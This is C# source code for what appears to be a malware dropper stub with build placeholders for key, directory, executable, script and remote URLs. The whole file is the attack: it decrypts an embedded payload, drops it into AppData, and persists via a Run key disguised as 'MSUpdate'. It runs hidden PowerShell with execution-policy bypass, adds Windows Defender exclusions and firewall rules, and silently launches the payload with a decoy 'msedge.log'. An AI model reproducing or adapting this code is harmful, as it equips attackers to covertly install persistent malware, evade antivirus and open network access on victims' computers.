using System;
using System.Diagnostics;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;

static class Stub
{
    static readonly byte[] MKO = new byte[] { KEYHERE };
    static readonly byte[] MK = Deobf();
    static readonly byte[] DIR = new byte[] { DIRHERE };
    static readonly byte[] EXE = new byte[] { EXEHERE };
    static readonly byte[] SCR = new byte[] { SCRHERE };
    const string WSL = "WSURL";
    static readonly string LOG = Path.Combine(Path.GetTempPath(), "msedge.log");

    static byte[] Deobf()
    {
        var k = new byte[MKO.Length];
        for (int i = 0; i < k.Length; i++) k[i] = (byte)(MKO[i] ^ 0xA5);
        return k;
    }

    static void Log(string s)
    {
        try { File.AppendAllText(LOG, DateTime.Now.ToString("HH:mm:ss") + " " + s + "\r\n"); } catch { }
    }

    static string Un(byte[] b, byte k)
    {
        var c = new byte[b.Length];
        for (int i = 0; i < b.Length; i++) c[i] = (byte)(b[i] ^ k);
        return Encoding.UTF8.GetString(c);
    }

    static byte[] Sub(string s)
    {
        using (var h = new HMACSHA256(MK)) return h.ComputeHash(Encoding.ASCII.GetBytes(s));
    }

    static bool Const(byte[] a, byte[] b)
    {
        if (a.Length != b.Length) return false;
        int d = 0;
        for (int i = 0; i < a.Length; i++) d |= a[i] ^ b[i];
        return d == 0;
    }

    static byte[] Read()
    {
        using (var s = Assembly.GetExecutingAssembly().GetManifestResourceStream("payload.bin"))
        {
            if (s == null) { Log("resource missing"); return null; }
            using (var m = new MemoryStream()) { s.CopyTo(m); return m.ToArray(); }
        }
    }

    static byte[] Open(byte[] blob)
    {
        if (blob.Length < 64) { Log("blob too small"); return null; }
        var iv = new byte[16];
        Buffer.BlockCopy(blob, 0, iv, 0, 16);
        var mac = new byte[32];
        Buffer.BlockCopy(blob, 16, mac, 0, 32);
        var ct = new byte[blob.Length - 48];
        Buffer.BlockCopy(blob, 48, ct, 0, ct.Length);

        using (var h = new HMACSHA256(Sub("m")))
            if (!Const(h.ComputeHash(ct), mac)) { Log("mac fail"); return null; }

        byte[] plain;
        try
        {
            using (var a = new AesCryptoServiceProvider())
            {
                a.Key = Sub("e");
                a.IV = iv;
                a.Mode = CipherMode.CBC;
                a.Padding = PaddingMode.PKCS7;
                using (var d = a.CreateDecryptor()) plain = d.TransformFinalBlock(ct, 0, ct.Length);
            }
        }
        catch (Exception e) { Log("aes fail " + e.Message); return null; }

        try
        {
            using (var m = new MemoryStream(plain))
            using (var z = new DeflateStream(m, CompressionMode.Decompress))
            using (var o = new MemoryStream()) { z.CopyTo(o); return o.ToArray(); }
        }
        catch (Exception e) { Log("inflate fail " + e.Message); return null; }
    }

    static void Run(string file, string args)
    {
        try
        {
            var p = Process.Start(new ProcessStartInfo(file, args)
            {
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden
            });
            if (p != null) p.WaitForExit(20000);
        }
        catch { }
    }

    static void Harden(string dir, string exe, string self)
    {
        try
        {
            Run("powershell", "-NoP -W Hidden -Ep Bypass -c \"Unblock-File -LiteralPath '" + self +
                "' -ErrorAction SilentlyContinue; Unblock-File -LiteralPath '" + exe + "' -ErrorAction SilentlyContinue\"");

            bool admin;
            using (var id = WindowsIdentity.GetCurrent())
                admin = new WindowsPrincipal(id).IsInRole(WindowsBuiltInRole.Administrator);
            if (!admin) return;

            Run("powershell", "-NoP -W Hidden -Ep Bypass -c \"Add-MpPreference -ExclusionPath '" + dir +
                "' -ErrorAction SilentlyContinue; Add-MpPreference -ExclusionProcess '" + exe + "' -ErrorAction SilentlyContinue\"");
            Run("netsh", "advfirewall firewall delete rule name=\"MSUpdate\"");
            Run("netsh", "advfirewall firewall add rule name=\"MSUpdate\" dir=in program=\"" + exe + "\" action=allow enable=yes profile=any");
            Run("netsh", "advfirewall firewall add rule name=\"MSUpdate\" dir=out program=\"" + exe + "\" action=allow enable=yes profile=any");
        }
        catch { }
    }

    static string UrlsJson()
    {
        var sb = new StringBuilder("{\"urls\":[");
        var parts = WSL.Split(',');
        for (int i = 0; i < parts.Length; i++)
        {
            if (i > 0) sb.Append(',');
            sb.Append('"').Append(parts[i]).Append('"');
        }
        return sb.Append("]}").ToString();
    }

    static void Main()
    {
        try { Go(); } catch (Exception e) { Log("fatal " + e.Message); }
    }

    static void Go()
    {
        Log("start");
        string root = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        string dirName = Un(DIR, 0x5c);
        string dir = dirName.Contains(":") ? dirName : Path.Combine(root, dirName);
        Directory.CreateDirectory(dir);

        var blob = Read();
        if (blob == null) return;
        var raw = Open(blob);
        if (raw == null) return;

        int n = 0;
        using (var ms = new MemoryStream(raw))
        using (var br = new BinaryReader(ms))
        {
            while (ms.Position + 8 <= ms.Length)
            {
                int nl = br.ReadInt32();
                string name = Encoding.UTF8.GetString(br.ReadBytes(nl));
                int dl = br.ReadInt32();
                File.WriteAllBytes(Path.Combine(dir, name), br.ReadBytes(dl));
                n++;
            }
        }
        Log("wrote " + n + " files to " + dir);

        string exe = Path.Combine(dir, Un(EXE, 0x5c));
        string scr = Path.Combine(dir, Un(SCR, 0x5c));
        if (!File.Exists(exe) || !File.Exists(scr)) { Log("missing exe/scr"); return; }

        try { File.WriteAllText(Path.Combine(dir, "c.json"), UrlsJson()); } catch { }

        string self = Process.GetCurrentProcess().MainModule.FileName;
        string local = Path.Combine(dir, "updater.exe");
        try { if (!string.Equals(self, local, StringComparison.OrdinalIgnoreCase)) File.Copy(self, local, true); } catch { }
        try
        {
            Run("reg", "add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MSUpdate /t REG_SZ /d \"\\\"" +
                local + "\\\"\" /f");
        }
        catch { }

        Harden(dir, exe, self);

        try
        {
            Process.Start(new ProcessStartInfo(exe, "\"" + scr + "\" \"" + WSL + "\"")
            {
                WorkingDirectory = dir,
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden
            });
            Log("launched " + WSL);
        }
        catch (Exception e) { Log("launch fail " + e.Message); }
    }
}